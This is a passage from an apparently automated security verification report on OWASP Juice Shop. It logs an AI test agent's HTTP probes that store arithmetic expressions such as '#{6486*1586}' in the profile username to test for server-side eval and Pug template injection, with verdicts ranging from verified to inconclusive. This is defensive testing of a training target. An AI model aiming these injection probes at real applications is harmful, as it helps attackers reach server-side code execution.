**Attack · step 51** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Repeat false expression #{6486+1585}
```

```http
POST /profile HTTP/1.1

username=vrf0fc20a37#{6486+1585}

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Control · step 52** · `GET /profile` as account-1 → 200, 5128 bytes

```text
Test agent: Repeat read: length 5128 again
Verifier's observation: its result returned
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

HTTP/1.1 200 OK
```

**Attack · step 53** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Repeat second true pair #{6486*1586}
```

```http
POST /profile HTTP/1.1

username=vrf0fc20a37#{6486*1586}

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Outcome · step 54** · `GET /profile` as account-1 → 200, 5132 bytes

```text
Test agent: Repeat read: length 5132 again
Verifier's observation: its result returned
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

HTTP/1.1 200 OK
```

**Attack · step 55** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Repeat second false pair #{6486+1586}
```

```http
POST /profile HTTP/1.1

username=vrf0fc20a37#{6486+1586}

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Control · step 56** · `GET /profile` as account-1 → 200, 5128 bytes

```text
Test agent: Repeat read: length 5128 again
Verifier's observation: its result returned
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

HTTP/1.1 200 OK
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/profile` as code.
- **Test** — Recorded 52 HTTP responses, including responses to syntax-breaking and balanced inputs, true and false conditions.
- **Result** — Each control's freshly computed result appeared in its own answer.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   POST /profile
Responses  baseline 302, 30 B · 200, 5130 B; crafted 302 · 200 · 500 · 302, 30 B · 200, 5132 B · 200, 5128 B

the agent said: "Username field containing #{expr} is persisted then eval()'d server-side on GET /profile, computing arithmetic expressions and reflecting the fresh result, proving server-side code execution."
```

</details>

Cross-run key `routes/userprofile.ts|code-eval` · files: `evidence/T-012-19a3ce55a7a91f68-exchanges.json`, `evidence/T-012-19a3ce55a7a91f68-poc.har`, `evidence/T-012-19a3ce55a7a91f68-code-execution-http-1.png`, `evidence/T-012-19a3ce55a7a91f68-code-execution-http-2.png` · [test details](#details-t-012)

<a id="t-059"></a>
#### 🟦 T-059 · Server-side eval of stored username — routes/userProfile.ts:65

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🔴 Critical, unchanged | CWE-94 · injection | clear | 2026-12-27 23:14 CET | [F-059](../assessment/appsec-assessment-juice-shop-standard.html#t-059) |

Runtime test: no result. No proof: the test ran, but fresh arithmetic results were not returned in the controls' answers.

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`, low confidence

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 7 | `POST /profile` | account-1 | 302, 30 bytes |
| 8 | `GET /profile` | account-1 | 200, 5134 bytes |
| 9 | `POST /profile` | account-1 | 302, 30 bytes |
| 10 | `GET /profile` | account-1 | 200, 5132 bytes |
| 11 | `POST /profile` | account-1 | 302, 30 bytes |
| 12 | `GET /profile` | account-1 | 200, 5134 bytes |
| 13 | `POST /profile` | account-1 | 302, 30 bytes |
| 14 | `GET /profile` | account-1 | 200, 5132 bytes |
| 15 | `POST /profile` | account-1 | 302, 30 bytes |
| 16 | `GET /profile` | account-1 | 200, 5137 bytes |
| 17 | `POST /profile` | account-1 | 302, 30 bytes |
| 18 | `GET /profile` | account-1 | 200, 5135 bytes |
| 19 | `POST /profile` | account-1 | 302, 30 bytes |
| 20 | `GET /profile` | account-1 | 500, 1044 bytes |
| 21 | `POST /profile` | account-1 | 302, 30 bytes |
| … | 37 more in the HAR file | | |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-059-poc.har`.

```text
Excerpts composed by the Verifier: the test agent composed no presentation.
```

**Normal request · step 41** (baseline input) · `POST /profile` as account-1 → 302, 30 bytes

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

⟦username=vrf74e5b29a_baseline⟧

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Normal request · step 42** (baseline input, read with /profile) · `GET /profile` as account-1 → 200, 5130 bytes

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

⟦HTTP/1.1 200 OK⟧
content-type: text/html; charset=utf-8

⟦<!DOCTYPE html><html lang="en"><head><title>OWASP Juice Shop</title><meta charset="utf-8"><meta name="description" content=""><meta name="keywords" content=""><meta name="viewport" content="width=device-width, initial-scale=1.0"><link rel="icon" type="image/x-icon"⟧ href="./assets/public/favicon_js.ico"><link rel="stylesheet" href="/vendor/beercss/beer.min.css"><link rel="stylesheet" href="/vendor/material-icons/material-icons.css"><link rel="stylesheet" href="./assets/public/css/roboto.css" type="text/css"><link rel="stylesheet" href="./assets/public/css/userProfile.css" type="text/css"><script type="module" src="/vendor/beercss/beer.min.js"></script><style>body { background: #303030 !important; color: #FFFFFF !important; }
article { background: #3e3e3e !important; }
button.fill { background-color: #4f6f7a !important; color: #FFFFFF !important; }
.profile-field label { color: #FFFFFF !important; font-size: 13px !important; display: block !important; margin-bottom: 4px; }
.profile-field
[…] excerpt; full record in HAR
```

**Normal request · step 51** (baseline input) · `POST /profile` as account-1 → 302, 30 bytes

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

⟦username=vrf74e5b29a_baseline⟧

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Normal request · step 52** (baseline input, read with /profile) · `GET /profile` as account-1 → 200, 5130 bytes

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

⟦HTTP/1.1 200 OK⟧
content-type: text/html; charset=utf-8

⟦<!DOCTYPE html><html lang="en"><head><title>OWASP Juice Shop</title><meta charset="utf-8"><meta name="description" content=""><meta name="keywords" content=""><meta name="viewport" content="width=device-width, initial-scale=1.0"><link rel="icon" type="image/x-icon"⟧ href="./assets/public/favicon_js.ico"><link rel="stylesheet" href="/vendor/beercss/beer.min.css"><link rel="stylesheet" href="/vendor/material-icons/material-icons.css"><link rel="stylesheet" href="./assets/public/css/roboto.css" type="text/css"><link rel="stylesheet" href="./assets/public/css/userProfile.css" type="text/css"><script type="module" src="/vendor/beercss/beer.min.js"></script><style>body { background: #303030 !important; color: #FFFFFF !important; }
article { background: #3e3e3e !important; }
button.fill { background-color: #4f6f7a !important; color: #FFFFFF !important; }
.profile-field label { color: #FFFFFF !important; font-size: 13px !important; display: block !important; margin-bottom: 4px; }
.profile-field
[…] excerpt; full record in HAR
```

**Attack · step 43** (true condition) · `POST /profile` as account-1 → 302, 30 bytes

```text
input, decoded: #{vrf74e5b29a_2146*7437}
input, decoded: username=#{vrf74e5b29a_2146*7437}
Compared with the normal request in step 41: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

⟦username=%23%7Bvrf74e5b29a_2146%2A7437%7D⟧

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 44** (true condition, read with /profile) · `GET /profile` as account-1 → 200, 5137 bytes

```text
its computed result in the answer: no
Compared with the normal request in step 42: same status 200; the answer differs (5130 → 5137 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

Visible text: OWASP Juice Shop arrow_back Back OWASP Juice Shop User Profile #{vrf74e5b29a_2146*7437} File Upload: Upload Picture or Image URL: Link Image Email: Role: diamond Become a deluxe member Username: Set Username
```

**Attack · step 45** (false condition) · `POST /profile` as account-1 → 302, 30 bytes

```text
input, decoded: #{vrf74e5b29a_2146+7437}
input, decoded: username=#{vrf74e5b29a_2146+7437}
Compared with the normal request in step 41: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

⟦username=%23%7Bvrf74e5b29a_2146%2B7437%7D⟧

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 46** (false condition, read with /profile) · `GET /profile` as account-1 → 200, 5137 bytes

```text
its computed result in the answer: no
Compared with the normal request in step 42: same status 200; the answer differs (5130 → 5137 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

Visible text: OWASP Juice Shop arrow_back Back OWASP Juice Shop User Profile #{vrf74e5b29a_2146+7437} File Upload: Upload Picture or Image URL: Link Image Email: Role: diamond Become a deluxe member Username: Set Username
```

**Attack · step 47** (true condition, second form) · `POST /profile` as account-1 → 302, 30 bytes

```text
input, decoded: #{vrf74e5b29a_2146*7438}
input, decoded: username=#{vrf74e5b29a_2146*7438}
Compared with the normal request in step 41: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

⟦username=%23%7Bvrf74e5b29a_2146%2A7438%7D⟧

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 48** (true condition, second form, read with /profile) · `GET /profile` as account-1 → 200, 5137 bytes

```text
its computed result in the answer: no
Compared with the normal request in step 42: same status 200; the answer differs (5130 → 5137 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

Visible text: OWASP Juice Shop arrow_back Back OWASP Juice Shop User Profile #{vrf74e5b29a_2146*7438} File Upload: Upload Picture or Image URL: Link Image Email: Role: diamond Become a deluxe member Username: Set Username
```

**Attack · step 49** (false condition, second form) · `POST /profile` as account-1 → 302, 30 bytes

```text
input, decoded: #{vrf74e5b29a_2146+7438}
input, decoded: username=#{vrf74e5b29a_2146+7438}
Compared with the normal request in step 41: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

⟦username=%23%7Bvrf74e5b29a_2146%2B7438%7D⟧

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 50** (false condition, second form, read with /profile) · `GET /profile` as account-1 → 200, 5137 bytes

```text
its computed result in the answer: no
Compared with the normal request in step 42: same status 200; the answer differs (5130 → 5137 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

Visible text: OWASP Juice Shop arrow_back Back OWASP Juice Shop User Profile #{vrf74e5b29a_2146+7438} File Upload: Upload Picture or Image URL: Link Image Email: Role: diamond Become a deluxe member Username: Set Username
```

**Attack · step 53** (true condition) · `POST /profile` as account-1 → 302, 30 bytes

```text
input, decoded: #{vrf74e5b29a_2146*7437}
input, decoded: username=#{vrf74e5b29a_2146*7437}
Compared with the normal request in step 41: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

⟦username=%23%7Bvrf74e5b29a_2146%2A7437%7D⟧

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 54** (true condition, read with /profile) · `GET /profile` as account-1 → 200, 5137 bytes

```text
its computed result in the answer: no
Compared with the normal request in step 42: same status 200; the answer differs (5130 → 5137 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

Visible text: OWASP Juice Shop arrow_back Back OWASP Juice Shop User Profile #{vrf74e5b29a_2146*7437} File Upload: Upload Picture or Image URL: Link Image Email: Role: diamond Become a deluxe member Username: Set Username
```

**Attack · step 55** (false condition) · `POST /profile` as account-1 → 302, 30 bytes

```text
input, decoded: #{vrf74e5b29a_2146+7437}
input, decoded: username=#{vrf74e5b29a_2146+7437}
Compared with the normal request in step 41: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

⟦username=%23%7Bvrf74e5b29a_2146%2B7437%7D⟧

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 56** (false condition, read with /profile) · `GET /profile` as account-1 → 200, 5137 bytes

```text
its computed result in the answer: no
Compared with the normal request in step 42: same status 200; the answer differs (5130 → 5137 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

Visible text: OWASP Juice Shop arrow_back Back OWASP Juice Shop User Profile #{vrf74e5b29a_2146+7437} File Upload: Upload Picture or Image URL: Link Image Email: Role: diamond Become a deluxe member Username: Set Username
```

**Attack · step 57** (true condition, second form) · `POST /profile` as account-1 → 302, 30 bytes

```text
input, decoded: #{vrf74e5b29a_2146*7438}
input, decoded: username=#{vrf74e5b29a_2146*7438}
Compared with the normal request in step 41: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

⟦username=%23%7Bvrf74e5b29a_2146%2A7438%7D⟧

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 58** (true condition, second form, read with /profile) · `GET /profile` as account-1 → 200, 5137 bytes

```text
its computed result in the answer: no
Compared with the normal request in step 42: same status 200; the answer differs (5130 → 5137 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

Visible text: OWASP Juice Shop arrow_back Back OWASP Juice Shop User Profile #{vrf74e5b29a_2146*7438} File Upload: Upload Picture or Image URL: Link Image Email: Role: diamond Become a deluxe member Username: Set Username
```

**Attack · step 59** (false condition, second form) · `POST /profile` as account-1 → 302, 30 bytes

```text
input, decoded: #{vrf74e5b29a_2146+7438}
input, decoded: username=#{vrf74e5b29a_2146+7438}
Compared with the normal request in step 41: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

⟦username=%23%7Bvrf74e5b29a_2146%2B7438%7D⟧

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 60** (false condition, second form, read with /profile) · `GET /profile` as account-1 → 200, 5137 bytes

```text
its computed result in the answer: no
Compared with the normal request in step 42: same status 200; the answer differs (5130 → 5137 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

Visible text: OWASP Juice Shop arrow_back Back OWASP Juice Shop User Profile #{vrf74e5b29a_2146+7438} File Upload: Upload Picture or Image URL: Link Image Email: Role: diamond Become a deluxe member Username: Set Username
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/profile` as code.
- **Test** — Recorded 52 HTTP responses, including responses to syntax-breaking and balanced inputs, true and false conditions.
- **Result** — fresh arithmetic results were not returned in the controls' answers.
- **Runtime test** — no result. No proof: the test ran, but fresh arithmetic results were not returned in the controls' answers.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   POST /profile
Responses  baseline 302, 30 B · 200, 5130 B; crafted 302 · 200 · 500 · 302, 30 B · 200, 5137 B

the agent said: "Stored username of form #{...} is passed to eval() server-side at userProfile.ts:65 when GET /profile is requested, so an arithmetic expression inside #{...} should be evaluated and reflected as the displayed username."

experiment check: fresh arithmetic results were not returned in the controls' answers
verdict not accepted: the engine-error probe has no checked negative form; cite boolean experiments for a negative verdict
verdict not accepted: the planned response observation cannot be compared (experiment of step 40)
```

</details>

Cross-run key `routes/userprofile.ts|code-eval` · files: `evidence/T-059-poc.har`, `evidence/T-059-server-side-eval-of-stored-username-http-1.png` · [test details](#details-t-059)

<a id="t-035"></a>
#### ⚪ T-035 · Attacker-controlled order lines evaluated in notevil — routes/b2bOrder.ts:23

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| ⚪ **Weakness only** (AppSec Analyzer, static analysis) | 🟠 High, unchanged | CWE-94 · injection | not-reviewed | 2026-12-27 23:20 CET | [F-035](../assessment/appsec-assessment-juice-shop-standard.html#t-035) |

Runtime test: no result. Agent stuck: it used the finding's three test plans without a proof. A new run may get further.

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`

**Requests**

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 3 | `POST /b2b/v2/orders` | account-1 | 500, 2955 bytes |
| 4 | `POST /b2b/v2/orders` | account-1 | 500, 2955 bytes |
| 5 | `POST /b2b/v2/orders` | account-1 | 500, 2699 bytes |
| 6 | `POST /b2b/v2/orders` | account-1 | 500, 2699 bytes |
| 7 | `POST /b2b/v2/orders` | account-1 | 500, 2987 bytes |
| 8 | `POST /b2b/v2/orders` | account-1 | 500, 2993 bytes |
| 9 | `POST /b2b/v2/orders` | account-1 | 500, 2980 bytes |
| 10 | `POST /b2b/v2/orders` | account-1 | 500, 2980 bytes |
| 11 | `POST /b2b/v2/orders` | account-1 | 500, 2955 bytes |
| 12 | `POST /b2b/v2/orders` | account-1 | 500, 2955 bytes |
| 13 | `POST /b2b/v2/orders` | account-1 | 500, 2699 bytes |
| 14 | `POST /b2b/v2/orders` | account-1 | 500, 2699 bytes |
| 15 | `POST /b2b/v2/orders` | account-1 | 500, 2987 bytes |
| 16 | `POST /b2b/v2/orders` | account-1 | 500, 2993 bytes |
| 17 | `POST /b2b/v2/orders` | account-1 | 500, 2980 bytes |
| … | 13 more in the HAR file | | |

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/b2b/v2/orders` as code.
- **Test** — Recorded 28 HTTP responses, including responses to syntax-breaking and balanced inputs, true and false conditions.
- **Result** — fresh arithmetic results were not returned in the controls' answers.
- **Verdict** — 🟡 **Undecided.** Agent stuck: it used the finding's three test plans without a proof.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   POST /b2b/v2/orders
Responses  baseline 200, 106 B; crafted 500 · 500, 2433 B · 200, 106 B

the agent said: "orderLinesData is evaluated as code by notevil; an identifier reference should error if unknown but succeed if known (e.g. a global like 'Array'), proving code evaluation even though the result is never reflected in the response."

experiment check: fresh arithmetic results were not returned in the controls' answers
```

</details>

Cross-run key `routes/b2border.ts|code-eval` · files: `evidence/T-035-poc.har` · [test details](#details-t-035)

### Template injection

<a id="t-079"></a>
#### 🟦 T-079 · Template injection — routes/userProfile.ts:90

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟠 High, unchanged | CWE-1336 · injection | needs-attention | 2026-12-27 23:17 CET | [F-079](../assessment/appsec-assessment-juice-shop-standard.html#t-079) |

Runtime test: no result. No proof: the test ran, but fresh arithmetic results were not returned in the controls' answers.

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`, low confidence

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 10 | `POST /profile` | account-1 | 302, 30 bytes |
| 11 | `GET /profile` | account-1 | 200, 5134 bytes |
| 12 | `POST /profile` | account-1 | 302, 30 bytes |
| 13 | `GET /profile` | account-1 | 200, 5132 bytes |
| 14 | `POST /profile` | account-1 | 302, 30 bytes |
| 15 | `GET /profile` | account-1 | 200, 5134 bytes |
| 16 | `POST /profile` | account-1 | 302, 30 bytes |
| 17 | `GET /profile` | account-1 | 200, 5132 bytes |
| 18 | `POST /profile` | account-1 | 302, 30 bytes |
| 19 | `GET /profile` | account-1 | 200, 5137 bytes |
| 20 | `POST /profile` | account-1 | 302, 30 bytes |
| 21 | `GET /profile` | account-1 | 200, 5135 bytes |
| 22 | `POST /profile` | account-1 | 302, 30 bytes |
| 23 | `GET /profile` | account-1 | 500, 1044 bytes |
| 24 | `POST /profile` | account-1 | 302, 30 bytes |
| … | 37 more in the HAR file | | |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-079-poc.har`.

```text
Excerpts composed by the Verifier: the test agent composed no presentation.
```

**Attack · step 47** (true condition) · `POST /profile` as account-1 → 302, 30 bytes

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/json

⟦{⟧"username":"#{ ⟦5229*4698⟧ }vrf2f23a5fa"}

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 48** (true condition, read with /profile) · `GET /profile` as account-1 → 200, 5139 bytes

```text
its computed result in the answer: no
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

Visible text: OWASP Juice Shop arrow_back Back OWASP Juice Shop User Profile #{ 5229*4698 }vrf2f23a5fa File Upload: Upload Picture or Image URL: Link Image Email: Role: diamond Become a deluxe member Username: Set Username
```

**Attack · step 49** (false condition) · `POST /profile` as account-1 → 302, 30 bytes

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/json

⟦{⟧"username":"#{ ⟦5229+4698⟧ }vrf2f23a5fa"}

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 50** (false condition, read with /profile) · `GET /profile` as account-1 → 200, 5139 bytes

```text
its computed result in the answer: no
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

Visible text: OWASP Juice Shop arrow_back Back OWASP Juice Shop User Profile #{ 5229+4698 }vrf2f23a5fa File Upload: Upload Picture or Image URL: Link Image Email: Role: diamond Become a deluxe member Username: Set Username
```

**Attack · step 51** (true condition, second form) · `POST /profile` as account-1 → 302, 30 bytes

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/json

⟦{⟧"username":"#{ ⟦5229*4699⟧ }vrf2f23a5fa"}

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 52** (true condition, second form, read with /profile) · `GET /profile` as account-1 → 200, 5139 bytes

```text
its computed result in the answer: no
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

Visible text: OWASP Juice Shop arrow_back Back OWASP Juice Shop User Profile #{ 5229*4699 }vrf2f23a5fa File Upload: Upload Picture or Image URL: Link Image Email: Role: diamond Become a deluxe member Username: Set Username
```

**Attack · step 53** (false condition, second form) · `POST /profile` as account-1 → 302, 30 bytes

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/json

⟦{⟧"username":"#{ ⟦5229+4699⟧ }vrf2f23a5fa"}

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 54** (false condition, second form, read with /profile) · `GET /profile` as account-1 → 200, 5139 bytes

```text
its computed result in the answer: no
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

Visible text: OWASP Juice Shop arrow_back Back OWASP Juice Shop User Profile #{ 5229+4699 }vrf2f23a5fa File Upload: Upload Picture or Image URL: Link Image Email: Role: diamond Become a deluxe member Username: Set Username
```

**Attack · step 57** (true condition) · `POST /profile` as account-1 → 302, 30 bytes

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/json

⟦{⟧"username":"#{ ⟦5229*4698⟧ }vrf2f23a5fa"}

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 58** (true condition, read with /profile) · `GET /profile` as account-1 → 200, 5139 bytes

```text
its computed result in the answer: no
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

Visible text: OWASP Juice Shop arrow_back Back OWASP Juice Shop User Profile #{ 5229*4698 }vrf2f23a5fa File Upload: Upload Picture or Image URL: Link Image Email: Role: diamond Become a deluxe member Username: Set Username
```

**Attack · step 59** (false condition) · `POST /profile` as account-1 → 302, 30 bytes

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/json

⟦{⟧"username":"#{ ⟦5229+4698⟧ }vrf2f23a5fa"}

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 60** (false condition, read with /profile) · `GET /profile` as account-1 → 200, 5139 bytes

```text
its computed result in the answer: no
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

Visible text: OWASP Juice Shop arrow_back Back OWASP Juice Shop User Profile #{ 5229+4698 }vrf2f23a5fa File Upload: Upload Picture or Image URL: Link Image Email: Role: diamond Become a deluxe member Username: Set Username
```

**Attack · step 61** (true condition, second form) · `POST /profile` as account-1 → 302, 30 bytes

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/json

⟦{⟧"username":"#{ ⟦5229*4699⟧ }vrf2f23a5fa"}

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 62** (true condition, second form, read with /profile) · `GET /profile` as account-1 → 200, 5139 bytes

```text
its computed result in the answer: no
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

Visible text: OWASP Juice Shop arrow_back Back OWASP Juice Shop User Profile #{ 5229*4699 }vrf2f23a5fa File Upload: Upload Picture or Image URL: Link Image Email: Role: diamond Become a deluxe member Username: Set Username
```

**Attack · step 63** (false condition, second form) · `POST /profile` as account-1 → 302, 30 bytes

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/json

⟦{⟧"username":"#{ ⟦5229+4699⟧ }vrf2f23a5fa"}

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 64** (false condition, second form, read with /profile) · `GET /profile` as account-1 → 200, 5139 bytes

```text
its computed result in the answer: no
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

Visible text: OWASP Juice Shop arrow_back Back OWASP Juice Shop User Profile #{ 5229+4699 }vrf2f23a5fa File Upload: Upload Picture or Image URL: Link Image Email: Role: diamond Become a deluxe member Username: Set Username
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/profile` as code.
- **Test** — Recorded 52 HTTP responses, including responses to syntax-breaking and balanced inputs, true and false conditions.
- **Result** — fresh arithmetic results were not returned in the controls' answers.
- **Runtime test** — no result. No proof: the test ran, but fresh arithmetic results were not returned in the controls' answers.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   POST /profile
Responses  baseline 302, 30 B · 200, 5130 B; crafted 302 · 200 · 500 · 302, 30 B · 200, 5139 B

the agent said: "Username is substituted unescaped into pug template source before compile; a pug interpolation stored as username executes server-side arithmetic, provable via harmless evaluation reflected on GET /profile."

experiment check: fresh arithmetic results were not returned in the controls' answers
```

</details>

Cross-run key `routes/userprofile.ts|CWE-1336` · files: `evidence/T-079-poc.har`, `evidence/T-079-template-injection-http-1.png` · [test details](#details-t-079)

<a id="t-042"></a>
#### 🟦 T-042 · Input compiled as template source — routes/userProfile.ts:90

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
